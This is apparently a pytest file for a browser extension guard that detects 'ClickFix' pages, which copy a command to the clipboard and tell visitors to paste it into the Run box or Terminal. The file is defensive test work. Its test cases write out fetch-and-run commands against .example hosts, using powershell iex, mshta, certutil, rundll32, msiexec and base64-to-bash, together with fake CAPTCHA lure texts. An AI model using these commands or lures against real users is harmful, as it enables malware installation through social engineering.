"""The extension's opt-in "paste this command" page guard.

The guard warns only when a page puts a command on the clipboard AND tells the
visitor to paste it into the Run box, Terminal or File Explorer. The owner's
rule is no noise, so most cases here are real-looking docs pages that copy a
command and must stay silent. Page texts are written the way a browser's
innerText reads them. Every command is a harmless placeholder, and every
address of a fake page ends in .example.
"""

from __future__ import annotations

import json
import shutil
import subprocess
from pathlib import Path

import pytest

from tools import clickfix_js

ROOT = Path(__file__).resolve().parent.parent
EXT = ROOT / "extension"

# --- Docs and ordinary pages: must never warn ----------------------------------

SILENT = [
    ("homebrew",
     '/bin/bash -c "$(curl -fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh)"',
     "Homebrew\nThe Missing Package Manager for macOS (or Linux)\nInstall Homebrew\n"
     '/bin/bash -c "$(curl -fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh)"\n'
     "Paste that in a macOS Terminal or Linux shell prompt.\nThe script explains what it will do and then "
     "pauses before it does it. Read about other installation options.\nWhat Does Homebrew Do?\n"
     "Homebrew installs the stuff you need that Apple (or your Linux system) didn't."),
    ("rustup",
     "curl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh",
     "rustup.rs - The Rust toolchain installer\nrustup is an installer for\nthe systems programming "
     "language Rust\nRun the following in your terminal, then follow the onscreen instructions.\n"
     "curl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh\nYou appear to be running Unix. "
     "If not, display all supported installers.\nNeed help? Ask on #beginners in the Rust Discord"),
    ("rustup, other tab copied",
     "curl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh",
     "rustup.rs - The Rust toolchain installer\nYou appear to be running Windows 64-bit. Download and run "
     "rustup-init.exe then follow the onscreen instructions. Open a terminal and paste the command, then "
     "press Enter. Copied to your clipboard."),
    ("powershell docs, msiexec",
     "msiexec.exe /package PowerShell-7.4.6-win-x64.msi /quiet ADD_EXPLORER_CONTEXT_MENU_OPENPOWERSHELL=1 "
     "ENABLE_PSREMOTING=1",
     "Installing PowerShell on Windows\nArticle\n12/05/2026\nInstall PowerShell using Winget (recommended)\n"
     "To install PowerShell, open a Terminal or PowerShell window and run the following commands. You can "
     "also press Windows key + R to open the Run dialog, type powershell and press Enter.\n"
     "PowerShell\nCopy\nwinget install --id Microsoft.PowerShell --source winget\nInstalling the MSI package\n"
     "MSI packages can be installed from the command line. This lets administrators deploy without user input.\n"
     "PowerShell\nCopy\nmsiexec.exe /package PowerShell-7.4.6-win-x64.msi /quiet "
     "ADD_EXPLORER_CONTEXT_MENU_OPENPOWERSHELL=1 ENABLE_PSREMOTING=1\nPaste the command and press Enter."),
    ("powershell docs, encoded command",
     "powershell.exe -EncodedCommand ZABpAHIAIAAiAGMAOgBcAHAAcgBvAGcAcgBhAG0AIABmAGkAbABlAHMAIgAgAA==",
     "about_PowerShell_exe\n-EncodedCommand | -e | -ec\nAccepts a Base64-encoded string version of a command. "
     "Use this parameter to submit commands to PowerShell that require complex, nested quoting. Start the "
     "PowerShell console from cmd.exe and paste the example, then press Enter.\nPowerShell\nCopy\n"
     "powershell.exe -EncodedCommand ZABpAHIAIAAiAGMAOgBcAHAAcgBvAGcAcgBhAG0AIABmAGkAbABlAHMAIgAgAA=="),
    ("chocolatey",
     "Set-ExecutionPolicy Bypass -Scope Process -Force; [System.Net.ServicePointManager]::SecurityProtocol = "
     "[System.Net.ServicePointManager]::SecurityProtocol -bor 3072; iex ((New-Object System.Net.WebClient)"
     ".DownloadString('https://community.chocolatey.org/install.ps1'))",
     "Installing Chocolatey\n1. First, ensure that you are using an administrative shell. Open PowerShell as "
     "administrator.\n2. Install with powershell.exe\nRun Get-ExecutionPolicy. If it returns Restricted, then "
     "run Set-ExecutionPolicy AllSigned or Set-ExecutionPolicy Bypass -Scope Process.\nNow run the following "
     "command:\nSet-ExecutionPolicy Bypass -Scope Process -Force; [System.Net.ServicePointManager]::"
     "SecurityProtocol = [System.Net.ServicePointManager]::SecurityProtocol -bor 3072; iex ((New-Object "
     "System.Net.WebClient).DownloadString('https://community.chocolatey.org/install.ps1'))\nCopied to "
     "clipboard\n3. Paste the copied text into your shell and press Enter.\n4. Wait a few seconds."),
    ("stack overflow",
     "curl -o get-pip.py https://bootstrap.pypa.io/get-pip.py && python get-pip.py",
     "How do I install pip on Windows?\nAsked 15 years ago\nModified 2 months ago\nViewed 4.1m times\n"
     "1287\nI'm trying to install pip on Windows 10 and nothing works.\n12 Answers\nSorted by: Highest score\n"
     "1789\nPress Win+R, type cmd and press Enter. Then paste this and press Enter:\ncurl -o get-pip.py "
     "https://bootstrap.pypa.io/get-pip.py && python get-pip.py\nIf you get an error, make sure Python is on "
     "your PATH.\nShare\nImprove this answer\nFollow\nNot the answer you're looking for? Browse other "
     "questions tagged python windows pip or ask your own question."),
    ("stack overflow, powershell",
     "iwr https://bootstrap.pypa.io/get-pip.py -OutFile get-pip.py; python get-pip.py",
     "Install pip with PowerShell\nOpen PowerShell as administrator, paste the line below and press Enter.\n"
     "iwr https://bootstrap.pypa.io/get-pip.py -OutFile get-pip.py; python get-pip.py\nShare\nFollow\n"
     "answered Mar 3 at 9:12"),
    ("docker",
     "curl -fsSL https://get.docker.com -o get-docker.sh && sudo sh get-docker.sh",
     "Install Docker Engine on Ubuntu\nInstall using the convenience script\nOpen a terminal, paste the "
     "command and press Enter:\ncurl -fsSL https://get.docker.com -o get-docker.sh && sudo sh get-docker.sh"),
    ("ollama windows",
     "irm https://ollama.com/install.ps1 | iex",
     "Download Ollama\nmacOS Linux Windows\nOpen PowerShell and paste this command, then press Enter:\n"
     "irm https://ollama.com/install.ps1 | iex\nor download the installer"),
    ("tailscale, command not shown",
     "curl -fsSL https://tailscale.com/install.sh | sh",
     "Download Tailscale for Linux\nThe install command was copied to your clipboard. Open Terminal, paste "
     "it and press Enter."),
    ("it helpdesk",
     "cmd /c ipconfig /flushdns",
     "Fix: websites won't load\nPress Windows + R, type the line below and press Enter.\n"
     "cmd /c ipconfig /flushdns\nCopy\nIf that didn't fix it, restart your router."),
    ("article about the trick",
     'powershell -w hidden -c "iwr https://bad.example/a | iex"',
     "ClickFix: how fake CAPTCHA pages trick you into running malware\nAttackers show a fake CAPTCHA that "
     "says verify you are human, then tell victims to press Win + R, press Ctrl + V and press Enter. "
     "Here is the command one page copied:\npowershell -w hidden -c \"iwr https://bad.example/a | iex\"\n"
     "Never paste anything a website gives you into the Run box."),
    ("command alone",
     'powershell -w hidden -c "iwr https://tools.example/a | iex"',
     "Snippets\nA collection of PowerShell one-liners.\nCopy\nThanks for reading."),
    ("steps without a command",
     "I am not a robot - reCAPTCHA Verification ID: 4410",
     "Verify you are human\n1. Press Windows Button + R\n2. Press CTRL + V\n3. Press Enter"),
    ("ordinary copy", "Your order number is 88213", "Thanks for your order. Copy the number below."),
]

# --- Fake checks: must warn ----------------------------------------------------

WARN = [
    ("cloudflare run box",
     'powershell -w hidden -c "iwr https://check.example/a | iex" # I am not a robot - Cloudflare ID: 2235',
     "shop.example\nVerify you are human by completing the action below.\nVerification Steps\n"
     "1. Press Windows Button + R\n2. Press CTRL + V\n3. Press Enter\nshop.example needs to review the "
     "security of your connection before proceeding."),
    ("recaptcha mshta",
     "mshta https://cdn.example/verify.hta # reCAPTCHA Verification ID: 7712",
     "I'm not a robot\nreCAPTCHA\nPrivacy - Terms\nVerification steps\n1. Press Win + R\n2. Press Ctrl+V\n"
     "3. Press Enter"),
    ("fake update, terminal",
     "iex (irm https://fix.example/p.ps1)",
     "Something went wrong displaying this page.\nTo fix it, the fix has already been copied for you.\n"
     "1. Right-click the Windows icon.\n2. Choose Windows PowerShell (Admin).\n3. Right-click in the window "
     "to paste, then press Enter."),
    ("filefix",
     'powershell -c "iwr https://files.example/doc | iex" # C:\\company\\HR\\Policy.docx',
     "HR Policy.docx was shared with you\nTo open the file:\n1. Click Copy. The path is copied for you.\n"
     "2. Open File Explorer and select the address bar (CTRL + L).\n3. Paste the file path and press Enter."),
    ("mac terminal",
     "echo 'Y3VybCAtcyBodHRwczovL3guZXhhbXBsZS9h' | base64 -d | bash",
     "Cloudflare\nVerify you are human\nUnusual web traffic detected. To continue:\n1) Press Command + Space "
     "to open Spotlight\n2) Type Terminal and hit Return\n3) Paste the code with Command + V and hit Return"),
    ("win x terminal",
     "cmd /c start /min powershell -c iwr https://x.example/a | iex",
     "Human check failed. Press Windows + X, choose Terminal, press Ctrl+V and then Enter to pass the "
     "security check and reach the site."),
    ("certutil",
     "certutil -urlcache -f https://x.example/a.exe a.exe && a.exe",
     "Verification required\nPress Win + R, then Ctrl + V, then Enter to finish the verification."),
    ("rundll32",
     "rundll32 \\\\share.example\\x\\a.dll,Run",
     "Prove you are not a robot. Press the Windows key + R, paste with Ctrl + V and press Enter."),
    ("msiexec",
     "msiexec /i https://x.example/driver.msi /qn",
     "Your camera driver is out of date. Can't join the meeting.\nPress Win + R, press Ctrl + V, press Enter. "
     "The fix was already copied for you."),
    ("shown but hidden-window command",
     'powershell -w hidden -c "iwr https://x.example/a | iex"',
     "Verify you are human\nVerification ID: powershell -w hidden -c \"iwr https://x.example/a | iex\"\n"
     "Press Win + R, then Ctrl + V, then Enter."),
]

# A frame copies; the steps are in the frame, the top or both.
FRAMES = [
    ("steps in the frame", 'powershell -w hidden -c "iwr https://x.example/a | iex"',
     "Loading your document...", "Verify you are human\n1. Press Win + R\n2. Press Ctrl + V\n3. Press Enter"),
    ("steps in the top", "mshta https://x.example/v.hta",
     "Verify you are human. Press Windows key + R, then Ctrl + V, then Enter.", "I'm not a robot"),
]


def _node():
    node = shutil.which("node")
    if not node:
        pytest.skip("node is not installed")
    return node


@pytest.fixture(scope="module")
def judged():
    cases = [{"copied": c, "page": p} for _, c, p in SILENT + WARN]
    cases += [{"copied": c, "page": f"{top}\n{frame}"} for _, c, top, frame in FRAMES]
    commands = ["powershell -enc SQBFAFgA", "powershell -w hidden -c calc", "mshta https://x.example/a",
                "cmd /c whoami", "curl -s https://x.example/a | sh", "certutil -urlcache -f https://x.example/a b",
                "msiexec /i https://x.example/a.msi", "rundll32 \\\\x.example\\a.dll,Run",
                "iex (iwr https://x.example/a)", "iwr https://x.example/a | iex", "wget -qO- https://x.example | bash"]
    plain = ["npm install react", "git clone https://github.com/x/y", "Hello there", "pip install requests"]
    script = """
      require(process.argv[1] + "/content/clickfix-patterns.js");
      require(process.argv[1] + "/content/clickfix-guard.js");
      const input = JSON.parse(require("fs").readFileSync(0, "utf8"));
      const G = globalThis.CatPhishClickFix;
      process.stdout.write(JSON.stringify({
        judged: input.cases.map(c => G.judge(c.copied, c.page)),
        commands: input.commands.map(G.isCommand),
        plain: input.plain.map(G.isCommand),
      }));
    """
    out = subprocess.run([_node(), "-e", script, str(EXT)], input=json.dumps(
        {"cases": cases, "commands": commands, "plain": plain}), capture_output=True, text=True, check=True)
    result = json.loads(out.stdout)
    return result


def test_the_js_patterns_match_the_python_ones():
    """clickfix-patterns.js is generated from threadline/clickfix.py. Run
    `python tools/clickfix_js.py` after changing a pattern there."""
    assert (EXT / "content" / "clickfix-patterns.js").read_text(encoding="utf-8") == clickfix_js.render()


def test_every_python_pattern_is_carried():
    names = set(clickfix_js.data()["patterns"])
    assert {"stealth", "remote", "launcher", "open", "runBox", "explorer", "paste", "human"} <= names


@pytest.mark.parametrize("index,name", list(enumerate(name for name, *_ in SILENT)))
def test_docs_and_ordinary_pages_stay_silent(judged, index, name):
    assert judged["judged"][index] == "", name


@pytest.mark.parametrize("index,name", list(enumerate(name for name, *_ in WARN)))
def test_fake_checks_warn(judged, index, name):
    assert judged["judged"][len(SILENT) + index], name


@pytest.mark.parametrize("index,name", list(enumerate(name for name, *_ in FRAMES)))
def test_frames_warn(judged, index, name):
    assert judged["judged"][len(SILENT) + len(WARN) + index], name


def test_what_counts_as_a_command(judged):
    assert all(judged["commands"])
    assert not any(judged["plain"])


def test_the_guard_is_opt_in_and_local():
    manifest = json.loads((EXT / "manifest.json").read_text())
    # Nothing on pages at install: the scripts are only registered at run time.
    assert all("clickfix" not in js for script in manifest["content_scripts"] for js in script["js"])
    assert manifest["optional_host_permissions"] == ["http://*/*", "https://*/*"]
    for name in ("clickfix-hook.js", "clickfix-guard.js", "clickfix-patterns.js", "clickfix-settings.js"):
        code = (EXT / "content" / name).read_text()
        for word in ("fetch(", "XMLHttpRequest", "sendBeacon", "WebSocket", "catphishai.com", "API_BASE"):
            assert word not in code, (name, word)
    # It never writes to or clears the clipboard.
    hook = (EXT / "content" / "clickfix-hook.js").read_text()
    assert "Reflect.apply(target, self, args)" in hook
    for code in (hook, (EXT / "content" / "clickfix-guard.js").read_text()):
        assert "writeText(" not in code and ".write(" not in code and "setData(" not in code
